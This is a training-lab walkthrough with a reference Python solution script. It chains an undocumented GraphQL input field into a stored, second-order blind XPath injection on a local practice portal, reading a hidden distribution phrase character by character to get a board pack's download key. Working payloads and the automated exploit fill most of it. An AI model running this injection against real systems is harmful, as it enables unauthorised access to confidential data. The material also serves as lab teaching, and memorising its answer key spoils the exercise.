# GQL-INS-04 · A directory card field to a board pack key

**Goal:** obtain the per-reset download key of the distributed Remuneration Committee pack.
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** Workplace GraphQL, `http://127.0.0.1:8780/graphql`
(introspection on), and the portal's pages. **Account:** jordan.reyes (an API token, and a portal session for the
page).

## Step 1: the way in (GraphQL)

1. Get an API token for jordan.reyes:

```bash
TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
```

2. Sign in at `http://127.0.0.1:8780/login` as jordan.reyes. The sidebar's People section has **My directory card**
   (`/settings/directory-card`): your desk, pronouns, status, your team, "Operations (Manchester)", and "14
   colleagues share your team". The page's editor saves pronouns, desk and status through the Workplace GraphQL
   API (its script, `hard-people-card.js`, sends `updateDirectoryCard(input: $input)` with those three fields).
   "Your team comes from the HR system and is updated each night."
3. Ask introspection what the mutation's input really takes:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "{ __type(name: \"DirectoryCardInput\") { inputFields { name description } } }"
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "{ __type(name: \"DirectoryCardInput\") { inputFields { name description } } }"
}
JSON
```

   Four fields, not three: `teamTag`, "The team colleagues are grouped with on directory cards, up to 160
   characters. Kept in step with the HR system, whose nightly sync sets it through this mutation." Nothing stops
   you from sending it. The schema also has `boardPacks` and `boardPack(id: ID!, distributionPhrase: String!)`,
   "Download a distributed Board committee pack. Committee members receive the distribution phrase from the company
   secretariat". List the packs:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "{ boardPacks { id committee meetingDate status } }"
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "{ boardPacks { id committee meetingDate status } }"
}
JSON
```

   `BP-REM-2026-12`, Remuneration Committee, 2026-12-10, **distributed**; one pack archived and one in preparation. A wrong
   phrase gets `"That distribution phrase doesn't open this pack."` (`INVALID_CODE`, 10 attempts every 5 minutes):
   the phrase has to be read, not guessed.

## Step 2: a stored team tag (GraphQL, second-order injection)

4. Store a tag with a quote:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "mutation ($t: String!) { updateDirectoryCard(input: {teamTag: $t}) { teamTag updated } }",
  "variables": {
    "t": "x' or 1=1 or 'a'='b"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "mutation ($t: String!) { updateDirectoryCard(input: {teamTag: $t}) { teamTag updated } }",
  "variables": {
    "t": "x' or 1=1 or 'a'='b"
  }
}
JSON
```

   `"teamTag": "x' or 1=1 or 'a'='b"`: saved as typed (only the length is checked). Nothing was evaluated yet.

## Step 3: the team count reads it (page, blind injection)

5. Reload the page:

```http
GET /settings/directory-card HTTP/1.1
Host: 127.0.0.1:8780
Cookie: nexacorp_portal_sid=<your session>
```

   "127 colleagues share your team": every card in the directory. With `x' or 1=2 or 'a'='b` the page says 0, and
   with `x' or (` it shows "Not available". The page counts the cards with your tag by pasting the stored tag into
   `count(/directory/directory-cards/card[@team-tag='…' and @employee!='E1104'])`. With the payload the predicate
   is `@team-tag='x' or 1=1 or ('a'='b' and @employee!='E1104')`.
6. The count can be any number below 127: in `x' or position()<=(N) or 'a'='b` the predicate keeps the cards whose position is at most
   N, so the page shows N. One stored tag and one page load read one number.
7. The pack. boardPacks shows four of its values (id, committee, meeting date, status). Store
   `x' or position()<=(count(//*[@id='BP-REM-2026-12']/@*)) or 'a'='b`: the page says 5. One attribute is not shown. Read its name: its length with
   `x' or position()<=(string-length(name(//*[@id='BP-REM-2026-12']/@*[last()]))) or 'a'='b` (19), then each character by its position in an alphabet that starts with `#` (so 0 means "not
   in this alphabet"):

```
x' or position()<=(string-length(substring-before('#abcdefghijklmnopqrstuvwxyz-',substring(name(//*[@id='BP-REM-2026-12']/@*[last()]),1,1)))) or 'a'='b
```

   The page says 4: `#abc` comes before the first character, so it is `d`. Character by
   character: **`distribution-phrase`**. `count(//@distribution-phrase)` is 1, so `//@distribution-phrase` is
   enough from here on.
8. The phrase: `string-length(//@distribution-phrase)` is 8, and each character by its position, as above:

```
x' or position()<=(string-length(substring-before('#abcdefghijklmnopqrstuvwxyz0123456789',substring(//@distribution-phrase,1,1)))) or 'a'='b
```

   Each payload must fit in 160 characters: this one has 140. An alphabet with capitals as well is too long, so ask
   it in two halves, one after the other. Eight characters later you have the phrase, for example `k7m2xq9p` (it changes at every reset). The download keys are
   in a section of the directory that the page's copy of it does not hold: the count reads the phrase, never the key.
9. Put your team back: `updateDirectoryCard(input: {teamTag: "Operations (Manchester)"})`.

## Step 4: the pack (GraphQL)

10. Open the pack with the phrase:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($id: ID!, $p: String!) { boardPack(id: $id, distributionPhrase: $p) { id file downloadKey expires } }",
  "variables": {
    "id": "BP-REM-2026-12",
    "p": "<phrase>"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($id: ID!, $p: String!) { boardPack(id: $id, distributionPhrase: $p) { id file downloadKey expires } }",
  "variables": {
    "id": "BP-REM-2026-12",
    "p": "<phrase>"
  }
}
JSON
```

    `"downloadKey": "BPK-…"`, the pack's per-reset download key. The lab is solved.

The patched build refuses a team tag with characters a team name does not need ("Team tags may use letters,
digits, spaces and & ( ) , . / - only."), and the page binds the stored tag as `$tag`: a tag stored before the patch
is compared as a value and counts 0 team mates.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""GQL-INS-04 reference solution: a directory card field to a Board pack key.

1. GraphQL, the way in: introspection shows DirectoryCardInput.teamTag, which the portal's card editor never sends,
   and boardPack(id, distributionPhrase); boardPacks gives the distributed pack's id.
2. GraphQL, stored: updateDirectoryCard(input: {teamTag}) saves any text up to 160 characters, as typed.
3. Page, second-order blind: People > My directory card counts the colleagues who share the stored team tag, and the
   tag is pasted into that count. x' or position()<=(N) or 'a'='b makes the count N, so one stored tag and one page
   load read one number: the pack's attributes, the name of the one boardPacks does not show, and the distribution
   phrase one character at a time (its position in an alphabet). The download keys are not in the copy of the
   directory the count reads.
4. GraphQL: boardPack(id, distributionPhrase) returns the pack's download key.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "GQL-INS-04"
USERNAME = "jordan.reyes"
MAX_TAG = 160
NAME_CHARS = "abcdefghijklmnopqrstuvwxyz-"
VALUE_CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_"
TEAM = re.compile(r"(\d+) colleagues? shares? your team")


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.requests = 0
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def call(self, method, path, body=None, content_type=None, bearer=False):
        headers = {"Accept": "application/json" if bearer else "text/html"}
        if bearer and self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        self.requests += 1
        try:
            with self.opener.open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")

    def graphql(self, query, variables=None):
        body = {"query": query, **({"variables": variables} if variables is not None else {})}
        status, text = self.call("POST", "/graphql", json.dumps(body), "application/json", bearer=True)
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/graphql did not answer JSON (HTTP {status})")


def first_error(reply):
    errors = reply.get("errors") or []
    return errors[0] if errors else None


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    web = Client(args.url)
    status, text = web.call("POST", "/api/auth/token", f"<tokenRequest><username>{USERNAME}</username><password>"
                                                       f"{args.password}</password></tokenRequest>", "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"no API token (HTTP {status})")
    web.token = token.group(1)

    # Step 1, GraphQL: what introspection shows and the web client does not use.
    reply = web.graphql('{ __type(name: "DirectoryCardInput") { inputFields { name description } } '
                        '__schema { queryType { fields { name args { name } } } } }')
    data = reply.get("data") or {}
    card_fields = [f["name"] for f in ((data.get("__type") or {}).get("inputFields") or [])]
    queries = {f["name"]: [a["name"] for a in f["args"]] for f in data["__schema"]["queryType"]["fields"]}
    if "teamTag" not in card_fields or "boardPack" not in queries or "boardPacks" not in queries:
        finish(False, reason="introspection does not show teamTag and the Board packs")
    phrase_arg = next(a for a in queries["boardPack"] if a != "id")
    log(f"DirectoryCardInput: {card_fields}; boardPack({', '.join(queries['boardPack'])})")
    packs = web.graphql("{ boardPacks { id committee meetingDate status } }")["data"]["boardPacks"]
    pack = next((p for p in packs if p["status"] == "distributed"), None)
    if not pack:
        finish(False, reason="no distributed Board pack")
    log(f"distributed pack: {pack['id']} ({pack['committee']}, {pack['meetingDate']})")
    original = web.graphql("{ myDirectoryCard { teamTag } }")["data"]["myDirectoryCard"]["teamTag"]

    # The page: sign in and follow the sidebar to the directory card.
    status, html = web.call("GET", "/login")
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"csrf_token": csrf.group(1), "username": USERNAME, "password": args.password})
    status, html = web.call("POST", "/login", form, "application/x-www-form-urlencoded")
    link = re.search(r'href="(/[^"]*directory-card[^"]*)"', html)
    if status != 200 or not link:
        finish(False, reason=f"no directory card link in the sidebar (HTTP {status})")
    card_page = link.group(1)

    def team_mates():
        status, page = web.call("GET", card_page)
        found = TEAM.search(page)
        return int(found.group(1)) if found else None

    log(f"{card_page}: team {original!r}, {team_mates()} team mates")

    # Step 2, GraphQL: store a team tag; step 3, page: the count it produces.
    def store(tag):
        if len(tag) > MAX_TAG:
            finish(False, reason=f"a question does not fit in {MAX_TAG} characters: {tag}")
        reply = web.graphql("mutation($t: String!) { updateDirectoryCard(input: {teamTag: $t}) { teamTag } }",
                            {"t": tag})
        error = first_error(reply)
        if error:
            finish(False, reason=f"the team tag was refused: {error.get('message')}")

    def count(number_expr):
        store(f"x' or position()<=({number_expr}) or 'a'='b")
        value = team_mates()
        if value is None:
            finish(False, reason=f"the card page shows no count for {number_expr}")
        return value

    store("x' or 1=1 or 'a'='b")
    every = team_mates()
    store("x' or 1=2 or 'a'='b")
    none = team_mates()
    log(f"stored conditions: true -> {every}, false -> {none} team mates")
    if not every or none != 0 or every <= len(VALUE_CHARS) // 2:
        finish(False, reason="the stored team tag does not change the count: the page is not injectable")
    if count("7") != 7:
        finish(False, reason="position() does not set the count")

    def read(string_expr, alphabet):
        """Characters by their position in a chunk of the alphabet, '#' first so that 0 means 'not here'."""
        length = count(f"string-length({string_expr})")
        chunk_size = len(alphabet)
        while len(f"x' or position()<=(string-length(substring-before('#{alphabet[:chunk_size]}',"
                  f"substring({string_expr},{length},1)))) or 'a'='b") > MAX_TAG:
            chunk_size //= 2
        chunks = [alphabet[i:i + chunk_size] for i in range(0, len(alphabet), chunk_size)]
        out = ""
        for i in range(1, length + 1):
            for chunk in chunks:
                n = count(f"string-length(substring-before('#{chunk}',substring({string_expr},{i},1)))")
                if n:
                    out += chunk[n - 1]
                    break
            else:
                finish(False, reason=f"character {i} of {string_expr} is outside the alphabet")
        return out

    node = f"//*[@id='{pack['id']}']"
    attributes = count(f"count({node}/@*)")
    name = read(f"name({node}/@*[last()])", NAME_CHARS)
    log(f"{pack['id']} has {attributes} attributes; the last is {name!r}")
    target = f"//@{name}" if count(f"count(//@{name})") == 1 else f"{node}/@{name}"
    phrase = read(target, VALUE_CHARS)
    log(f"{name}: {phrase}")
    store(original)

    # Step 4, GraphQL: the pack's download.
    reply = web.graphql(f"query($id: ID!, $p: String!) {{ boardPack(id: $id, {phrase_arg}: $p) "
                        f"{{ id file downloadKey expires }} }}", {"id": pack["id"], "p": phrase})
    download = (reply.get("data") or {}).get("boardPack")
    if not download:
        finish(False, reason=f"boardPack refused the phrase: {(first_error(reply) or {}).get('message')}")
    finish(True, pack=download["id"], downloadKey=download["downloadKey"], requests=web.requests)


if __name__ == "__main__":
    main()
```
